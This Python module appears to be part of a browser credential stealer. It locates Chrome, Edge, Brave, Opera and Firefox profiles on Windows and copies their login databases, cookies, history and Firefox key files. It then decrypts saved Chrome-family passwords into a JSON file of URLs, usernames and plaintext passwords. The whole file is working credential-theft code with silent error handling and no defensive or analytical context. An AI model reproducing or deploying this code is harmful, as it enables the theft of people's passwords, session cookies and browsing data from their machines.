import os, shutil, json, sqlite3
from common.crypto import chrome_key_from_local_state, decrypt_chrome_password

PROFILES = {
    "chrome": os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
    "edge": os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
    "brave": os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
    "opera": os.path.expandvars(r"%APPDATA%\Opera Software\Opera Stable"),
}
FIREFOX = os.path.expandvars(r"%APPDATA%\Mozilla\Firefox\Profiles")

def _copy(src, dst):
    try:
        shutil.copy2(src, dst)
        return True
    except Exception:
        return False

def collect(out_dir: str):
    bdir = os.path.join(out_dir, "browsers")
    os.makedirs(bdir, exist_ok=True)
    for name, root in PROFILES.items():
        if not os.path.isdir(root):
            continue
        out = os.path.join(bdir, name)
        os.makedirs(out, exist_ok=True)
        ls = os.path.join(root, "Local State")
        key = None
        if os.path.isfile(ls):
            try:
                key = chrome_key_from_local_state(ls)
            except Exception:
                key = None
        for prof in os.listdir(root):
            pdir = os.path.join(root, prof)
            if not os.path.isdir(pdir):
                continue
            for fname in ("Login Data", "Cookies", "History", "Web Data"):
                src = os.path.join(pdir, fname)
                if not os.path.isfile(src):
                    continue
                dst = os.path.join(out, f"{prof}_{fname}".replace(" ", "_"))
                _copy(src, dst)
                if fname == "Login Data" and key:
                    _decrypt_logins(dst, key, out)
    if os.path.isdir(FIREFOX):
        for prof in os.listdir(FIREFOX):
            pdir = os.path.join(FIREFOX, prof)
            if not os.path.isdir(pdir):
                continue
            out = os.path.join(bdir, "firefox", prof)
            os.makedirs(out, exist_ok=True)
            for fname in ("logins.json", "cookies.sqlite", "places.sqlite", "key4.db"):
                src = os.path.join(pdir, fname)
                if os.path.isfile(src):
                    _copy(src, os.path.join(out, fname))

def _decrypt_logins(path: str, key: bytes, out: str):
    try:
        con = sqlite3.connect(path)
        cur = con.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        rows = []
        for url, user, enc in cur.fetchall():
            try:
                pw = decrypt_chrome_password(enc, key)
            except Exception:
                pw = ""
            rows.append({"url": url, "user": user, "password": pw})
        with open(os.path.join(out, "decrypted_logins.json"), "w", encoding="utf-8") as f:
            json.dump(rows, f, indent=2, ensure_ascii=False)
        con.close()
    except Exception:
        pass
